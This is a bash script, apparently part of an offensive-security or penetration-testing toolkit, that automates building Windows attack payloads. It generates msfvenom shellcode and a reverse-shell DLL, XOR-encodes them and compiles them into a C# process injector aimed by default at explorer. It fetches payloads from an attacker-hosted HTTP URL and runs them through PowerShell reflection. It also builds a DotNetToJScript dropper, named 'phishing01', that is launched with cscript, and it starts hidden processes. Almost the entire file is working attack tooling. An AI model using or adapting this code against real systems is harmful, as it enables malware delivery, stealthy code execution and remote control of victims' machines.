#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

source "$SCRIPTDIR/shellcode_tools.sh"

prepare_injection_defaults() {
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="Kernel32"
    fi
    if [[ -z $target_src_dir ]]; then
        target_src_dir="Injection"
    fi
    if [[ -z $injection_src_dir ]]; then
        injection_src_dir="Injection"
    fi
    if [[ $payload_output == *"encoded"* ]]; then
        payload_output="${payload_output/encoded_/}"
    fi
    if [[ -z $InjectionProcessName ]]; then
        InjectionProcessName="explorer"
    fi
}

compile_injection() {
    prepare_injection_defaults    
    echo "Compiling injection payload with method: $InjectionMethod"
    if [[ -d $injection_src_dir ]]; then
        rm -rf $injection_src_dir
    fi
    cp -rf $SCRIPTDIR/../cs/Injection $injection_src_dir
    if [[ ! -f $injection_src_dir/$injection_src_dir.csproj ]]; then
        echo "Going to move original csproj file to $injection_src_dir/$injection_src_dir.csproj"
        mv $injection_src_dir/Injection.csproj $injection_src_dir/$injection_src_dir.csproj
    fi
    if [[ -z "$encoded_payload_output" ]] && [[ $InjectionMethod != "DllInjection" ]]; then
        echo "Encoded payload output is not set"
        return 1
    fi
    if [[ ! -f "$encoded_payload_output" ]] && [[ $InjectionMethod != "DllInjection" ]]; then
        echo "Encoded payload output file does not exist"
        return 1
    fi
    if [[ -z $target_build_dir ]]; then
        target_build_dir="build"
    fi
    local payload_name=""
    if [[ $InjectionMethod == "DllInjection" ]] || [[ $InjectionPayloadType == "download" ]]; then
        echo "DllInjection method selected"
        if [[ ! -z $encoded_payload_output ]]; then
            payload_name=$encoded_payload_output
            payload_name=$(echo $payload_name | sed 's/^\.\///g')
        fi
        sed -i -E 's/\{payload\}//g' $injection_src_dir/Program.cs
        sed -i -E 's/injector\.Inject\(payload\);//g' $injection_src_dir/Program.cs
    else
        echo "Going to inject payload into $InjectionProcessName using method $InjectionMethod"
        payload=$(cat $encoded_payload_output)
        payload=$(escape_sed "$payload")
        payload_name=$encoded_payload_output
        payload_name=$(echo $payload_name | sed 's/^\.\///g')
        echo  "s/\{payload\}/$payload/g" > temp.sed
        sed -i -E -f temp.sed $injection_src_dir/Program.cs
        echo "Payload injected successfully"
    fi
    local InjectionDownloadUrl="http://$http_ip:$http_port/$payload_name"
    echo "Injection Method: $InjectionMethod"
    sed -i -E 's/\{InjectionMethod\}/'"$InjectionMethod"'/g' $injection_src_dir/Program.cs
    echo "Injection Process Name: $InjectionProcessName"
    sed -i -E 's/\{InjectionProcessName\}/'"$InjectionProcessName"'/g' $injection_src_dir/Program.cs
    echo "Injection Process ID: $InjectionProcessId"
    sed -i -E 's/\{InjectionProcessId\}/'"$InjectionProcessId"'/g' $injection_src_dir/Program.cs
    echo "Download URL: $InjectionDownloadUrl"
    InjectionDownloadUrl=$(escape_sed "$InjectionDownloadUrl")
    sed -i -E 's/\{DownloadUrl\}/'"$InjectionDownloadUrl"'/g' $injection_src_dir/Program.cs
    echo "Payload Type: $InjectionPayloadType"
    local InjectionPayloadTypeLocal=$(escape_sed "$InjectionPayloadType")
    sed -i -E 's/\{PayloadType\}/'"$InjectionPayloadTypeLocal"'/g' $injection_src_dir/Program.cs
    local InjectionPayloadLoadPathLocal="$InjectionPayloadLoadPath"
    InjectionPayloadLoadPathLocal=$(escape_sed "$InjectionPayloadLoadPathLocal")
    sed -i -E 's/\{PayloadLoadPath\}/'"$InjectionPayloadLoadPathLocal"'/g' $injection_src_dir/Program.cs
    local InjectionPayloadReflectionStringLocal="$InjectionPayloadReflectionString"
    InjectionPayloadReflectionStringLocal=$(escape_sed "$InjectionPayloadReflectionStringLocal")
    sed -i -E 's/\{PayloadReflectionString\}/'"$InjectionPayloadReflectionStringLocal"'/g' $injection_src_dir/Program.cs
    build_dotnet "$injection_src_dir"
}

create_injection_payload_shellcode() {

    if [[ ! -z $InjectionPayloadType ]] && [[ $InjectionPayloadType == "download" ]]; then
        create_injection_payload_download
    else
        create_injection_payload_shellcode_embedded
    fi
 }

 create_injection_payload_shellcode_embedded() {
    create_msfvenom_raw
    encode_msfvenom_xor_csharp
    compile_injection
    unzip -o "$target_build_dir"
    run_windows_reflection_powershell "$target_build_dir/$dotnet_project_name.exe"    
 }

 create_injection_payload_download() {
    
    create_msfvenom_raw
    local target_binary="$payload_output"
    echo "Target binary: $target_binary"
    encode_binary "$target_binary"
    local InjectionPayloadType=download
    compile_injection
    unzip -o "$target_build_dir"
    run_windows_reflection_powershell "$target_build_dir/$dotnet_project_name.exe"

 }

create_injection_payload_dll() {

    if [[ -z $injection_payload_type ]]; then
        injection_payload_type="msfvenom"
    fi
    if [[ $injection_payload_type == "msfvenom" ]]; then
        create_injection_payload_dll_msfvenom
    elif [[ $injection_payload_type == "custom" ]]; then
        echo "Creating custom injection payload with file: $1"
        create_injection_payload_dll_custom "$1"
    else
        echo "Invalid injection payload type: $injection_payload_type"
        return 1
    fi
}

create_injection_payload_dll_msfvenom() {
    get_dll_shellcode_reverse_shell
    echo "payload: $payload_output"
    encode_binary "$payload_output"
    echo "encoded payload: $encoded_payload_output"
    payload_output="$encoded_payload_output"
    local InjectionPayloadLoadPath="$RANDOM"
    compile_injection
}

create_injection_payload_dll_custom() {
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="DllInjection"
    elif [[ $InjectionMethod != "DllInjection" ]]; then
        echo "Invalid method inside DLL injection: $InjectionMethod. Valid option is: DllInjection"
        return 1
    fi
    local payload_output=$1
    if [[ -z $payload_output ]]; then
        echo "Did not provide payload output for custom DLL injection"
        return 1
    fi
    local encoded_payload_output
    encoded_payload_output=$(encode_binary "$dll_name")    
    payload_output="$encoded_payload_output"
    compile_injection
}

create_DotNetToJScript() {
    local url="https://github.com/nicholas-yjtang/DotNetToJScript/archive/refs/heads/master.zip"
    if [[ -z $dotnet_project_name ]]; then
        dotnet_project_name="phishing01"
    fi
    local dotnet_to_jscript_dir="DotNetToJScript"
    echo "Creating DotNetToJScript project $dotnet_project_name"
    if [[ ! -d $dotnet_to_jscript_dir ]]; then
        echo "Downloading DotNetToJScript project"
        wget -q $url -O master.zip
        unzip -q master.zip
        rm master.zip
        mv DotNetToJScript-master $dotnet_to_jscript_dir
    fi    
    if [[ -d $dotnet_project_name ]]; then
        rm -rf $dotnet_project_name
    fi
    cp -rf $dotnet_to_jscript_dir $dotnet_project_name
    if [[ ! -f $dotnet_project_name/$dotnet_project_name.sln ]]; then
        mv $dotnet_project_name/$dotnet_to_jscript_dir.sln $dotnet_project_name/$dotnet_project_name.sln
    fi
    local payload_format="csharp"
    generate_msfvenom_payload
    payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' $dotnet_project_name/ExampleAssembly/ShellClass.cs
    sed -i -E "s/TestClass\.cs/ShellClass.cs/g" $dotnet_project_name/ExampleAssembly/ExampleAssembly.csproj
    local dotnet_command="msbuild"
    local dotnet_target_platform="Any CPU"
    build_dotnet "$dotnet_project_name"
    local target_command="DotNetToJScript.exe ExampleAssembly.dll --lang=Jscript --ver=v4  -c ShellClass -o demo.js"
    run_dotnet "$dotnet_project_name"
    unzip -o $target_build_dir.zip
    generate_windows_download "$target_build_dir/demo.js" "C:\\Windows\\Temp\\demo.js"
    echo "cmd /c \"cscript.exe c:\\Windows\\Temp\\demo.js\""
}

get_command_hidden_instance() {

    if [[ -z $process_name ]]; then
        echo "Process name not set"
        return 1
    fi
    output_cmd="Start-Process -WindowStyle Hidden -FilePath $process_name"
    echo "$output_cmd"

}
